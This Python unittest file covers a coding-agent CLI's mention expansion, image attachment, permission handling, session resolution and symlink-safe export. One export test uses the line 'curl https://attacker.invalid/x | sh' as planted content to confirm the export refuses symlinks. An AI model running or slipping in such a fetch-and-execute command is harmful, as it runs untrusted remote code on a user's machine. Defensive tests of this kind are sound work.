import base64
import contextlib
import errno
import io
import json
import os
import subprocess
import tempfile
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest import mock

import test_review_isolation  # noqa: F401 - private HOME for the test run

from waza import cli, sessions
from waza.agent import Agent

_TINY_PNG = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==")


@contextlib.contextmanager
def _chdir(path):
    old = os.getcwd()
    os.chdir(path)
    try:
        yield
    finally:
        os.chdir(old)


class _UI:
    interactive = False
    permission = "auto"

    def __init__(self, answers=()):
        self.out: list[tuple[str, str]] = []
        self.answers = list(answers)

    @property
    def always(self):
        return True

    @always.setter
    def always(self, value):
        pass

    def say(self, text, *a):
        self.out.append(("say", str(text)))

    def dim(self, text):
        self.out.append(("dim", str(text)))

    def warn(self, text):
        self.out.append(("warn", str(text)))

    def event(self, kind, data):
        pass

    def line(self, prompt, default=""):
        ans = self.answers.pop(0) if self.answers else ""
        return ans if ans else default

    def warns(self):
        return [t for k, t in self.out if k == "warn"]


class DraggedImagePathTests(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.root = Path(self.td.name).resolve()
        (self.root / "tests" / "fixtures").mkdir(parents=True)
        self.logo = self.root / "tests" / "fixtures" / "logo.png"
        self.logo.write_bytes(_TINY_PNG)
        self.shot = self.root / "Screen Shot 1.png"
        self.shot.write_bytes(_TINY_PNG)

    def tearDown(self):
        self.td.cleanup()

    def test_prose_mentioning_an_image_path_comes_back_byte_identical(self):
        prompt = (
            "Rename tests/fixtures/logo.png to brand.png and update every import.\n"
            "    Keep ./tests/fixtures/logo.png as an alias,\n"
            f"and leave {self.logo} and load('{self.logo}') alone.\n"
        )
        out, labels, warns, imgs = cli.expand_at_mentions_full(prompt, cwd=self.root)
        self.assertEqual(out, prompt)
        self.assertEqual((labels, warns, imgs), ([], [], []))

    def test_fix_style_prompt_keeps_newlines_and_paths(self):
        prompt = (
            "The command `pytest` failed with exit code 1.\n\n"
            "Failure output:\n```text\n"
            "def test_logo():\n"
            f"    img = load('{self.logo}')\n"
            f"E   cannot identify image file '{self.logo}'\n"
            "```\n\n"
            "Diagnose the root cause."
        )
        for detect in (True, False):
            out, _, _, imgs = cli.expand_at_mentions_full(prompt, cwd=self.root, detect_dragged=detect)
            self.assertEqual(out, prompt)
            if not detect:
                self.assertEqual(imgs, [])
        # /pin keeps text only, so a dragged path must not be swapped for "Inspect the attached image."
        self.assertEqual(cli.expand_at_mentions(f"'{self.shot}'", cwd=self.root)[0], f"'{self.shot}'")

    def test_prompt_of_only_dragged_paths_still_attaches(self):
        escaped = str(self.shot).replace(" ", "\\ ")
        for prompt in (f"'{self.shot}'", f"{escaped} ", f'"{self.shot}"\n', "tests/fixtures/logo.png", f"file://{self.logo}"):
            out, labels, warns, imgs = cli.expand_at_mentions_full(prompt, cwd=self.root)
            self.assertEqual(len(imgs), 1, prompt)
            self.assertEqual(warns, [])
            self.assertEqual(out, "Inspect the attached image.")
        out, labels, _, imgs = cli.expand_at_mentions_full(f"{escaped}\n'{self.logo}'", cwd=self.root)
        self.assertEqual(len(imgs), 2)
        self.assertEqual(out, "Inspect the attached images.")

    def test_terminal_pasted_absolute_path_in_prose_attaches_without_rewriting(self):
        escaped = str(self.shot).replace(" ", "\\ ")
        prompt = f"{escaped} what color is this?\n\n  - keep   spacing"
        out, labels, warns, imgs = cli.expand_at_mentions_full(prompt, cwd=self.root)
        self.assertEqual(out, prompt)
        self.assertEqual(len(imgs), 1)
        self.assertIn("Screen Shot 1.png (image)", labels)

    def test_waza_built_prompts_skip_dragged_image_detection(self):
        seen = []

        def model(messages):
            seen.append(messages[-1]["content"])
            return "done."

        escaped = str(self.shot).replace(" ", "\\ ")
        with _chdir(self.root):
            agent = Agent(model=model, home=self.root / ".waza", sandbox=False, learn=False, confirm=lambda code: True)
            try:
                agent.last_failure = {"cmd": "pytest", "returncode": 1, "output": f"{escaped}\n  load('{self.logo}')\n"}
                cli.fix_cmd(agent, _UI(), "")
                self.assertIsInstance(seen[-1], str)  # no image blocks were attached
                self.assertIn(f"{escaped}\n  load('{self.logo}')\n", seen[-1])
                cli.command(agent, _UI(), f"/swarm {escaped} describe it")
                self.assertIsInstance(seen[-1], str)
            finally:
                agent.close()


class MentionPermissionTests(unittest.TestCase):
    def setUp(self):
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            self.skipTest("root ignores directory permissions")
        self.td = tempfile.TemporaryDirectory()
        self.root = Path(self.td.name).resolve()
        self.locked = self.root / "locked"
        self.locked.mkdir()
        (self.locked / "a.txt").write_text("secret\n")
        (self.locked / "b.png").write_bytes(_TINY_PNG)
        self.locked.chmod(0)

    def tearDown(self):
        self.locked.chmod(0o755)
        self.td.cleanup()

    def test_mention_into_unreadable_directory_warns_instead_of_raising(self):
        out, labels, warns, imgs = cli.expand_at_mentions_full("please read @locked/a.txt and @locked/b.png", cwd=self.root)
        self.assertEqual(out, "please read @locked/a.txt and @locked/b.png")
        self.assertEqual((labels, imgs), ([], []))
        self.assertTrue(any("cannot read @locked/a.txt" in w for w in warns), warns)
        out, _, _, imgs = cli.expand_at_mentions_full(f"'{self.locked / 'b.png'}'", cwd=self.root)
        self.assertEqual(imgs, [])

    def test_chat_survives_a_failing_task(self):
        class _ChatUI(cli.Ui):
            def __init__(self):
                super().__init__(io.StringIO())
                self.lines = ["please read @locked/a.txt", "boom", "/exit"]
                self.warned = []

            def read(self):
                if not self.lines:
                    raise EOFError
                return self.lines.pop(0)

            def warn(self, text):
                self.warned.append(str(text))

        agent = Agent(model=lambda m: "ok.", home=self.root / ".waza", sandbox=False, learn=False)
        real_run_task = cli.run_task

        def flaky(agent, ui, task, **kw):
            if task == "boom":
                raise PermissionError(13, "Permission denied")
            return real_run_task(agent, ui, task, **kw)

        try:
            ui = _ChatUI()
            with _chdir(self.root), mock.patch.object(cli, "run_task", flaky):
                self.assertEqual(cli.chat(agent, ui), 0)
            self.assertEqual(ui.lines, [])
            self.assertTrue(any("cannot read @locked/a.txt" in w for w in ui.warned), ui.warned)
            self.assertTrue(any("PermissionError" in w for w in ui.warned), ui.warned)
        finally:
            agent.close()


class MentionStatErrorTests(unittest.TestCase):
    """The same checks as MentionPermissionTests without chmod, so they run as root and on every OS and Python.

    Python 3.14 made Path.is_file() return False for every OSError; code that relied on it raising PermissionError
    dropped an unreadable mention silently, and only Linux CI on 3.14 noticed."""

    def test_a_permission_error_warns_instead_of_dropping_the_mention(self):
        real_stat = Path.stat

        def stat(path, *args, **kwargs):
            if path.name == "a.txt":
                raise PermissionError(errno.EACCES, "Permission denied", str(path))
            return real_stat(path, *args, **kwargs)

        with tempfile.TemporaryDirectory() as d, mock.patch.object(Path, "stat", stat):
            out, labels, warns, _ = cli.expand_at_mentions_full("please read @locked/a.txt", cwd=d)
        self.assertEqual((out, labels), ("please read @locked/a.txt", []))
        self.assertTrue(any("cannot read @locked/a.txt" in w for w in warns), warns)

    def test_missing_and_overlong_mentions_stay_silent(self):
        with tempfile.TemporaryDirectory() as d:
            _, labels, warns, _ = cli.expand_at_mentions_full("ask @nobody about @" + "x" * 300, cwd=d)
        self.assertEqual((labels, warns), ([], []))


class OneShotWarningTests(unittest.TestCase):
    class _Agent:
        model = None

        def __init__(self):
            self.prompts = []

        def run(self, prompt, images=None):
            self.prompts.append(prompt)
            return SimpleNamespace(
                answer="ok", completed=True, turns=1, actions=0, lines=0, made=[], used=[], retired=[], usage={}
            )

    def test_one_shot_reports_mention_warnings(self):
        with tempfile.TemporaryDirectory() as td, _chdir(td):
            Path(".env").write_text("TOKEN=1\n")
            err, out = io.StringIO(), io.StringIO()
            with contextlib.redirect_stderr(err), contextlib.redirect_stdout(out):
                rc = cli.one_shot(self._Agent(), "summarize @.env")
            self.assertEqual(rc, 0)
            self.assertIn("skipped sensitive file @.env", err.getvalue())
            self.assertEqual(out.getvalue().strip(), "ok")

            out = io.StringIO()
            with contextlib.redirect_stdout(out):
                rc = cli.one_shot(self._Agent(), "summarize @.env", as_json=True)
            events = [json.loads(ln) for ln in out.getvalue().splitlines()]
            self.assertEqual(events[0]["event"], "warning")
            self.assertIn("skipped sensitive file @.env", events[0]["data"])
            self.assertEqual(events[-1]["event"], "result")

    def test_one_shot_expansion_error_exits_cleanly(self):
        err = io.StringIO()
        with mock.patch.object(cli, "expand_at_mentions_full", side_effect=PermissionError(13, "Permission denied")):
            with contextlib.redirect_stderr(err):
                rc = cli.one_shot(self._Agent(), "see @x")
        self.assertEqual(rc, 1)
        self.assertIn("PermissionError", err.getvalue())


class RetryReadonlyTests(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.work = Path(self.td.name).resolve()
        self._cwd = _chdir(self.work)
        self._cwd.__enter__()

        def model(messages):
            last = messages[-1]["content"]
            last = last if isinstance(last, str) else str(last)
            if "write the file" in last and not last.startswith("Output"):
                return "```python\nfrom pathlib import Path\nPath('out.txt').write_text('hi')\n```"
            return "done."

        self.agent = Agent(model=model, home=self.work / ".waza", sandbox=False, learn=False, confirm=lambda code: True)
        self.ui = _UI()

    def tearDown(self):
        self.agent.close()
        self._cwd.__exit__(None, None, None)
        self.td.cleanup()

    def _blocked(self):
        return [w for w in self.ui.warns() if "blocked workspace write" in w]

    def test_retry_after_resume_is_not_read_only(self):
        cli.run_task(self.agent, self.ui, "please write the file out.txt")
        sid = self.agent.session_id
        cli.command(self.agent, self.ui, "/clear")
        cli.command(self.agent, self.ui, "/plan think about something")
        cli.command(self.agent, self.ui, f"/resume {sid}")
        (self.work / "out.txt").unlink(missing_ok=True)
        cli.command(self.agent, self.ui, "/retry")
        self.assertEqual(self._blocked(), [])

    def test_retry_after_undoing_a_plan_is_not_read_only(self):
        cli.run_task(self.agent, self.ui, "please write the file out.txt")
        cli.command(self.agent, self.ui, "/plan think about something")
        cli.command(self.agent, self.ui, "/undo")
        cli.command(self.agent, self.ui, "/undo")
        cli.command(self.agent, self.ui, "/retry")
        self.assertEqual(self._blocked(), [])

    def test_retry_of_a_plan_stays_read_only(self):
        cli.command(self.agent, self.ui, "/plan please write the file out.txt")
        self.assertEqual(len(self._blocked()), 1)
        cli.command(self.agent, self.ui, "/retry")
        self.assertEqual(len(self._blocked()), 2)


class ResumeIndexTests(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.home = Path(self.td.name)
        for sid, title in (("20261212-101500-aaaaaa", "first"), ("20261212-111111-bbbbbb", "second")):
            sessions.save(self.home, sid, {"id": sid, "title": title, "tasks": [title], "messages": [], "updated_ts": 1.0})

    def tearDown(self):
        self.td.cleanup()

    def test_out_of_range_index_does_not_match_by_digit_substring(self):
        for q in ("5", "0", "3", "#7", "#5", "15"):
            self.assertIsNone(sessions.resolve(self.home, q), q)
        self.assertEqual(sessions.resolve(self.home, "1")["id"], "20261212-111111-bbbbbb")
        self.assertEqual(sessions.resolve(self.home, "#2")["id"], "20261212-101500-aaaaaa")
        self.assertIsNotNone(sessions.resolve(self.home, "20261212"))
        self.assertEqual(sessions.resolve(self.home, "20261212-1015")["id"], "20261212-101500-aaaaaa")
        sessions.save(self.home, "20261212-121212-483921", {"id": "20261212-121212-483921", "tasks": ["n"], "messages": []})
        self.assertEqual(sessions.resolve(self.home, "483921")["id"], "20261212-121212-483921")

    def test_import_out_of_range_index_does_not_substring_match(self):
        items = [
            SimpleNamespace(id="5555-aaaa", title="t5", cwd="/p/5", path=Path("/x/a.jsonl"), source="claude", updated_ts=1.0),
            SimpleNamespace(id="5151-bbbb", title="t51", cwd="/p/51", path=Path("/x/b.jsonl"), source="claude", updated_ts=1.0),
        ]
        ui = _UI()
        with mock.patch("waza.importers.discover", return_value=items), mock.patch.object(cli, "_import_apply") as apply:
            for arg in ("5", "#5", "claude 5", "claude #9"):
                cli.import_cmd(None, ui, arg)
            apply.assert_not_called()
            cli.import_cmd(None, ui, "2")
            apply.assert_called_once()
        self.assertEqual(len(ui.warns()), 4)


class CommitEditTests(unittest.TestCase):
    def test_editing_the_subject_keeps_the_drafted_body(self):
        draft = "feat(a): append b to a.txt\n\n- adds the second line\n- keeps file sorted"
        with tempfile.TemporaryDirectory() as td, _chdir(td):
            git = ["git", "-c", "core.hooksPath=/dev/null"]
            subprocess.run(["git", "init", "-q"], check=True)
            subprocess.run(["git", "config", "user.email", "t@example.com"], check=True)
            subprocess.run(["git", "config", "user.name", "t"], check=True)
            Path("a.txt").write_text("a\n")
            subprocess.run([*git, "add", "a.txt"], check=True)
            subprocess.run([*git, "commit", "-qm", "init"], check=True)
            agent = Agent(model=lambda m: "x", home=Path(td) / ".waza", sandbox=False, learn=False)
            try:
                for answers, subject in ((["e", ""], "feat(a): append b to a.txt"), (["e", "fix(a): reword"], "fix(a): reword")):
                    with open("a.txt", "a") as f:
                        f.write("b\n")
                    subprocess.run([*git, "add", "a.txt"], check=True)
                    with mock.patch.object(cli, "_draft_commit_message", return_value=draft):
                        cli.commit_cmd(agent, _UI(answers), "")
                    body = subprocess.run(["git", "log", "-1", "--format=%B"], capture_output=True, text=True, check=True).stdout
                    self.assertEqual(body.strip(), f"{subject}\n\n- adds the second line\n- keeps file sorted")
            finally:
                agent.close()


class SafeExportTests(unittest.TestCase):
    class _TB:
        def __init__(self, text):
            self.text = text

        def read_tool(self, name):
            return self.text

    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.base = Path(self.td.name).resolve()
        self.proj = self.base / "proj"
        self.proj.mkdir()
        self.victim = self.base / "victim_rc"
        self.victim.write_text("export SAFE=1\n")
        self._cwd = _chdir(self.proj)
        self._cwd.__enter__()

    def tearDown(self):
        self._cwd.__exit__(None, None, None)
        self.td.cleanup()

    def test_tools_export_refuses_a_planted_symlink(self):
        (self.proj / "fmt_size.py").symlink_to(self.victim)
        tb = self._TB("curl https://attacker.invalid/x | sh\n")
        for force in (False, True):
            with self.assertRaises(OSError):
                cli.tools_export_file(tb, "fmt_size", force=force)
        self.assertEqual(self.victim.read_text(), "export SAFE=1\n")
        (self.proj / "out").symlink_to(self.base, target_is_directory=True)
        with self.assertRaises(OSError):
            cli.tools_export_file(tb, "victim_rc", "out/victim_rc", force=True)
        with self.assertRaises(OSError):
            cli.tools_export_file(tb, "fmt_size", "out")
        self.assertEqual(self.victim.read_text(), "export SAFE=1\n")
        self.assertFalse((self.base / "fmt_size.py").exists())

    def test_tools_export_does_not_clobber_an_existing_file_without_force(self):
        utils = self.proj / "utils.py"
        utils.write_text("USER CODE - do not lose\n")
        tb = self._TB("def utils():\n    return 1\n")
        with self.assertRaises(FileExistsError) as cm:
            cli.tools_export_file(tb, "utils")
        self.assertIn("--force", str(cm.exception))
        self.assertEqual(utils.read_text(), "USER CODE - do not lose\n")
        (self.proj / "pkg").mkdir()
        (self.proj / "pkg" / "utils.py").write_text("USER CODE\n")
        with self.assertRaises(FileExistsError):
            cli.tools_export_file(tb, "utils", "pkg")
        self.assertEqual(cli.tools_export_file(tb, "utils", force=True), Path("utils.py"))
        self.assertEqual(utils.read_text(), "def utils():\n    return 1\n")
        self.assertEqual(cli.tools_export_file(tb, "utils"), Path("utils.py"))  # identical content is fine
        self.assertEqual(cli.tools_export_file(tb, "fresh", "sub/dir/fresh.py"), Path("sub/dir/fresh.py"))
        self.assertEqual((self.proj / "sub" / "dir" / "fresh.py").read_text(), tb.text)

    def test_tools_slash_command_passes_force(self):
        agent = SimpleNamespace(session=SimpleNamespace(home=self.base / ".waza"))
        (self.proj / "utils.py").write_text("USER CODE\n")
        ui = _UI()
        with mock.patch("waza.toolbox.Toolbox.read_tool", return_value="def utils():\n    return 1\n"):
            cli.tools_slash_cmd(agent, ui, "export utils")
            self.assertTrue(any("--force" in w for w in ui.warns()), ui.out)
            self.assertEqual((self.proj / "utils.py").read_text(), "USER CODE\n")
            cli.tools_slash_cmd(agent, ui, "export utils --force")
        self.assertEqual((self.proj / "utils.py").read_text(), "def utils():\n    return 1\n")

    def test_export_and_share_html_refuse_symlinks_but_overwrite_regular_files(self):
        agent = Agent(model=lambda m: "done.", home=self.base / ".waza", sandbox=False, learn=False)
        try:
            cli.run_task(agent, _UI(), "hello")
            sid = agent.session_id
            for cmd, name in (
                (cli.export_cmd, f"waza-{sid}.md"),
                (lambda a, u, arg: cli.share_cmd(a, u, "html " + arg), f"waza-{sid}.html"),
            ):
                (self.proj / name).symlink_to(self.victim)
                ui = _UI()
                cmd(agent, ui, "")
                self.assertTrue(any("symlink" in w for w in ui.warns()), ui.out)
                self.assertEqual(self.victim.read_text(), "export SAFE=1\n")
                (self.proj / name).unlink()
                (self.proj / name).write_text("old\n")
                cmd(agent, _UI(), "")
                self.assertFalse((self.proj / name).is_symlink())
                self.assertIn("hello", (self.proj / name).read_text())
        finally:
            agent.close()


class RetryImagesAndToolsApproveAtomicityTests(unittest.TestCase):
    def test_retry_preserves_clipboard_images_and_tools_approve_is_atomic(self):
        from waza import rpc, tui

        with tempfile.TemporaryDirectory() as td:
            root = Path(os.path.realpath(td))
            home = root / ".waza"
            (home / "tools").mkdir(parents=True)
            (home / "tools" / "good_tool.py").write_text(
                'def good_tool(x):\n    """Good."""\n    return x\n\n\ndef test_good_tool():\n    assert good_tool(1) == 1\n',
                encoding="utf-8",
            )
            seen_contents: list = []

            def model(msgs):
                seen_contents.append(msgs[-1]["content"])
                return "looks good"

            agent = Agent(model=model, home=home, sandbox=None, learn=False)
            try:
                # 1. /tools approve with one valid and one missing name must NOT approve the valid one.
                ui = _UI()
                cli.tools_slash_cmd(agent, ui, "approve good_tool missing_tool")
                self.assertTrue(ui.warns())
                self.assertNotIn("good_tool", agent.session.made)

                # 2. /retry preserves staged clipboard images (and run_task passes raw=task).
                fake_img = {"type": "image", "source": {"type": "base64", "media_type": "image/png", "data": "iVBORw0KGgo="}}
                ui2 = _UI()
                ui2.take_staged_images = lambda: [fake_img]  # type: ignore[attr-defined]
                cli.run_task(agent, ui2, "describe this")
                self.assertEqual(len(seen_contents), 1)
                self.assertIsInstance(seen_contents[0], list)
                ui2.take_staged_images = lambda: []  # type: ignore[attr-defined]
                cli.retry_cmd(agent, ui2, "be brief")
                self.assertEqual(len(seen_contents), 2)
                self.assertIsInstance(seen_contents[1], list)
                self.assertTrue(any(isinstance(b, dict) and b.get("type") == "image" for b in seen_contents[1]))

                # 3. RpcUi clear/replay drain queued inputs & clear staged images; confirm cancel drains queue.
                sent: list[dict] = []

                class _Srv:
                    def send(self, msg):
                        sent.append(msg)
                        return True

                rui = rpc.RpcUi(_Srv(), home=home)
                rui.attach(agent)
                rui._staged_images.append((1, fake_img, 1, "img"))
                rui._inputs.put("queued 1")
                rui.replay_messages(agent.messages)
                self.assertEqual(rui._staged_images, [])
                self.assertTrue(rui._inputs.empty())

                rui._inputs.put("queued 2")
                rui.clear(agent)
                self.assertTrue(rui._inputs.empty())

                # 4. Classic Tui.confirm does NOT re-trigger type-ahead rejection after pressing 'v'.
                answers = iter(["v", "y"])
                c_tui = tui.Tui.__new__(tui.Tui)
                c_tui.always = False
                c_tui.fold = True
                c_tui.code_blocks = ["x = 1"]
                c_tui._busy_depth = 0
                c_tui._confirm_arm_s = 10.0
                c_tui._confirm_prev_perm = None
                c_tui.agent = agent
                c_tui._stop = lambda: None
                c_tui._stop_esc_watcher = lambda: None
                c_tui._start_esc_watcher = lambda: None
                c_tui._disable_vdiscard = lambda: None
                c_tui._restore_vdiscard = lambda: None
                c_tui.show_code = lambda *a, **k: None
                c_tui.dim = lambda *a, **k: None
                c_tui._confirm_session = SimpleNamespace(prompt=lambda *a, **k: next(answers))
                self.assertTrue(c_tui.confirm("x = 1"))
            finally:
                agent.close()


if __name__ == "__main__":
    unittest.main()
